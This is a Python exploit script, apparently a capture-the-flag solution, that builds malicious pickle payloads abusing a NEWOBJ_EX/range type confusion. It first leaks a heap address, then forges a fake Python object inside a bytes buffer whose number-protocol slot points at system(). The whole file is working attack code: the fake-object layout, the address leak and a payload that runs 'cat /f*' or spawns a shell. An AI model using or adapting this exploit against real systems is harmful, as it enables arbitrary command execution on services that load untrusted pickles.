"""Self-contained fake-object exploit for the NEWOBJ_EX/range confusion.

Primitive: range.tp_new(range, complex(num_args_bits, imag_bits), {})
 -> range_from_array reads args[0] = imag_bits (a raw pointer P)
 -> PyNumber_Index(P) = Py_TYPE(P)->tp_as_number->nb_index(P), RDI=P

We craft a bytes object B whose *data* IS a self-referential fake object:
  B_data[0x00:0x08] = command   ("cat /f*\\0" or "sh\\0")     <- system(RDI=&B_data) runs this
  B_data[0x08:0x10] = &B_data                                  <- ob_type -> faketype=B_data
  B_data[0x60:0x68] = &B_data                                  <- faketype->tp_as_number = fake_nm = B_data
  B_data[0xA8:0xB0] = 0                                        <- faketype->tp_flags (no LONG bit)
  B_data[0x108:0x110] = &system (0x639c90)                     <- fake_nm->nb_index = system

Then item = &B_data ; PyNumber_Index(&B_data) -> system(command).

Needs to know &B_data. With ASLR off it's deterministic (leak once, then bake).
"""
import struct, sys
from pk import *

SYSTEM = 0x639c90
BYTES_DATA_OFF = 0x20   # PyBytesObject.ob_sval

def build_B(addr, cmd=b'cat /f*\x00'):
    """addr = runtime address of B's data (ob_sval)."""
    size = 0x120
    buf = bytearray(size)
    assert len(cmd) <= 8
    buf[0:len(cmd)] = cmd
    struct.pack_into('<Q', buf, 0x08, addr)      # ob_type = faketype = &B_data
    struct.pack_into('<Q', buf, 0x60, addr)      # tp_as_number = fake_nm = &B_data
    struct.pack_into('<Q', buf, 0xA8, 0)         # tp_flags = 0
    struct.pack_into('<Q', buf, 0x108, SYSTEM)   # nb_index = system
    return bytes(buf)

def leak_payload():
    """Create B (identically to exploit) then leak &B via slice-as-args default case.
       slice(B,0,0).start == B  => num_args = &B  -> 'range expected at most 3 args, got &B'.
       &B_data = &B + 0x20."""
    B = build_B(0)   # content irrelevant for leak; size must match exploit for same alloc
    out  = PROTO + b'\x02'
    out += gpu_global('builtins','range')        # cls (unused for leak, but keep alloc pattern identical)
    # --- allocate B first (same as exploit) ---
    out += binbytes(B)
    out += BINPUT + b'\x01'                       # memo[1] = B
    out += POP                                    # drop B from stack (keep only range cls)... actually keep stack clean
    # build slice(B,0,0)
    out += gpu_global('builtins','slice')
    out += BINGET + b'\x01'                        # B
    out += BININT1 + b'\x00'
    out += BININT1 + b'\x00'
    out += TUPLE3 + REDUCE
    out += EMPTY_DICT
    out += NEWOBJ_EX
    out += STOP
    return out

def exploit_payload(bdata_addr, cmd=b'cat /f*\x00'):
    B = build_B(bdata_addr, cmd)
    out  = PROTO + b'\x02'
    out += gpu_global('builtins','range')         # cls
    # allocate B identically to leak (first alloc)
    out += binbytes(B)
    out += BINPUT + b'\x01'
    out += POP
    # args = complex(real_bits=1, imag_bits=&B_data)  -> num_args=1, args[0]=&B_data
    out += gpu_global('builtins','complex')
    out += binfloat_u64(1)                          # num_args = 1
    out += binfloat_u64(bdata_addr)                 # args[0] = &B_data
    out += TUPLE2 + REDUCE
    out += EMPTY_DICT
    out += NEWOBJ_EX                                # PyNumber_Index(&B_data) -> system(cmd)
    out += STOP
    return out

if __name__ == '__main__':
    mode = sys.argv[1] if len(sys.argv) > 1 else 'leak'
    if mode == 'leak':
        sys.stdout.write(leak_payload().hex())
    elif mode == 'exp':
        addr = int(sys.argv[2], 0)
        cmd = (sys.argv[3].encode() + b'\x00') if len(sys.argv) > 3 else b'cat /f*\x00'
        sys.stdout.write(exploit_payload(addr, cmd).hex())
